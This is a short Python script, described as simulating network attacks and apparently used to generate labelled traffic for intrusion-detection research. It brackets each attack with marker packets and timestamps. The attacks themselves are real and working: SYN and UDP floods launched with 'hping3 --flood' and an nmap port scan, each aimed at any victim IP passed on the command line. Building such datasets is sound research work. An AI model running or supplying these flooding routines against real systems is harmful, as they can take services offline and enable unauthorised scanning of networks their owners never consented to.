from scapy.all import send, IP, TCP
from datetime import datetime, timezone
from os import system
from time import sleep

def send_marker(marker_type, victim_ip):
    marker_packet = IP(dst=victim_ip)/TCP(
        dport=9999,  # Special port for markers
        flags="E",  # Flags ECN-Echo (not common)
        seq=0x4D41524B if marker_type == "start" else 0x454E444D  # "MARK" o "ENDM" en hex
    )
    send(marker_packet, verbose=0)

def syn_flood(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching SYN Flood...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"hping3 -S -p 80 --flood {victim_ip} &")
    sleep(duration)
    system("pkill hping3")
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time

def udp_flood(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching UDP Flood...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"hping3 --udp -p 53 --flood {victim_ip} &")
    sleep(duration)
    system("pkill hping3")
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time

def port_scan(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching Port Scanning...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"nmap -p 1-1000 {victim_ip} &")
    sleep(duration)
    system("pkill nmap")
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time

if __name__ == "__main__":
    from argparse import ArgumentParser

    parser = ArgumentParser(description="Simulate a network attack")
    parser.add_argument("victim_ip", help="IP address of the victim")
    parser.add_argument("--type", default="syn_flood", choices=["syn_flood", "udp_flood", "port_scan"], help="Type of attack (default: syn_flood)")
    parser.add_argument("--duration", type=int, default=60, help="Duration of the attack in seconds (default: 60)")
    args = parser.parse_args()

    if args.type == "syn_flood":
        start, end = syn_flood(args.victim_ip, args.duration)
    elif args.type == "udp_flood":
        start, end = udp_flood(args.victim_ip, args.duration)
    elif args.type == "port_scan":
        start, end = port_scan(args.victim_ip, args.duration)

    print(f"Attack started at: {start}")
    print(f"Attack ended at: {end}")
